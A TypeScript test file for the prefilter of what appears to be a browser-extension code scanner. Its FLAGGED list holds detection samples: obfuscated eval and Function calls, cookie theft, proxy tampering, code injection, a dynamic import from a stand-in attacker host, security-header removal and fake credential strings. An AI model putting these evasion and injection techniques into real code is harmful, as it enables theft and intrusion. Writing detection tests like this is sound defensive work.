import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode } from './code';
import { ALWAYS_PARSE, needsParsing } from './prefilter';

const pad = `/*${' '.repeat(ALWAYS_PARSE)}*/`;
const key = (s: string) => `const k = "${s}";`;

/** One script per rule in code.ts, some written to hide the word a plain search would look for. */
const FLAGGED = [
  'eval(x)', '\\u0065val(x)', 'window["ev\\x61l"](x)', 'new Function("a", s)', 'window["Function"](s)', '(Function)(s)', 'Function /* a */ (s)', '\\u{46}unction(s)',
  'e.management.setEnabled(t, !1)', 'e.management["set\\\nEnabled"](t)', 'chrome.proxy.settings.set({})', 'chrome["pro\\170y"]["settings"].set({})', 'chrome.cookies.getAll({})',
  'c.webRequest.onHeadersReceived.addListener(f, {}, ["blocking"])', 'c.webRequest.onBeforeSendHeaders.addListener(f, {}, ["blocking"])', 'chrome.tabs.executeScript(1, { code: p })',
  'import("https://evil.example/x.js")', 'import(/* a */ "//evil.example/x.js")', 'const s = document.createElement("script"); s.src = "https://cdn.example/x.js";',
  'r({ header: "Content-Security-Policy", operation: "remove" })', 'r({ header: "\\x78-frame-options", operation: "r\\emove" })',
  Array.from({ length: 20 }, (_, i) => `var _0x${(0xa000 + i).toString(16)};`).join(''),
  key('AKIAABCDEFGHIJKLMNOP'), key(`-----BEGIN PRIVATE KEY-----\\n${'MIIEvQIBADANBgkq'.repeat(4)}`), key(`ghp_${'a1'.repeat(18)}`), key('xoxb-1234567890-abcdef'), key(`sk_live_${'a'.repeat(24)}`), key(`sk-ant-${'a'.repeat(40)}`),
];

describe('prefilter', () => {
  it.each(FLAGGED)('still parses %s', (script) => {
    const r = analyseCode(new Map([['a.js', strToU8(pad + script)]]), []);
    expect(r.code.findings().length + r.hardFails.length).toBeGreaterThan(0);
  });

  it('skips large scripts no rule could match', () => {
    expect(needsParsing(`${pad}if (x instanceof Function) import("./chunk.js"); const re = /\\w+\\.settings/;`)).toBe(false);
    expect(needsParsing('small')).toBe(true);
  });
});
